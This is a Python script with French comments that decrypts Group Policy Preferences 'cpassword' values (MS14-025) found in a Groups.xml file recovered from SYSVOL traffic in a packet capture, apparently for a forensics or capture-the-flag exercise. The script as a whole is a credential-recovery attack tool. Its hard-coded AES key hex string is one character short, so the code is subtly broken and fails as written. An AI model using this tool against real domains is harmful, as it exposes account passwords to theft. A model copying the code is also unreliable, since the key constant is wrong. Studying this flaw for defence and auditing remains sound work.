#!/usr/bin/env python3
"""
gpp_groups_xml_cpassword_decrypt.py

Contexte : pcap d'un boot Active Directory. Un fichier
Groups.xml est récupéré depuis le partage SYSVOL (trafic SMB2), contenant
des mots de passe "cpassword" chiffrés en AES-256-CBC.

Vulnérabilité : MS14-025 / CVE-2014-1812. Microsoft a publié la clé AES
statique utilisée pour chiffrer ces mots de passe dans son SDK (2012).
N'importe quel utilisateur du domaine ayant accès à SYSVOL peut donc les
déchiffrer.

Usage:
    pip install pycryptodome --break-system-packages
    python3 gpp_groups_xml_cpassword_decrypt.py "j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw"
"""
import base64
import sys

from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

# Clé AES-256 statique publiée par Microsoft (MS14-025) — connue publiquement,
# c'est précisément la faille : cette clé permet de déchiffrer TOUS les
# cpassword GPP jamais générés par cette fonctionnalité.
GPP_AES_KEY = bytes.fromhex(
    "4e9906e8fcb66cc9faf49310620ffee8f496e806cc057990209b09a433b66c1"
)


def decrypt_cpassword(cpassword_b64: str) -> str:
    # Le cpassword GPP utilise du base64 "url-safe" avec padding manquant
    padded = cpassword_b64 + "=" * (-len(cpassword_b64) % 4)
    encrypted = base64.urlsafe_b64decode(padded)

    cipher = AES.new(GPP_AES_KEY, AES.MODE_CBC, iv=b"\x00" * 16)
    decrypted = cipher.decrypt(encrypted)

    # Le résultat est en UTF-16LE, potentiellement avec du padding PKCS7 ou
    # des octets nuls résiduels selon l'implémentation d'origine.
    try:
        decrypted = unpad(decrypted, 16)
    except ValueError:
        pass  # padding déjà propre ou absent

    return decrypted.decode("utf-16-le", errors="ignore").rstrip("\x00")


if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(f"Usage: {sys.argv[0]} <cpassword_base64>", file=sys.stderr)
        print("Le cpassword se trouve dans l'attribut cpassword= de Groups.xml",
              file=sys.stderr)
        sys.exit(1)

    plaintext = decrypt_cpassword(sys.argv[1])
    print(f"[+] Mot de passe déchiffré : {plaintext}")
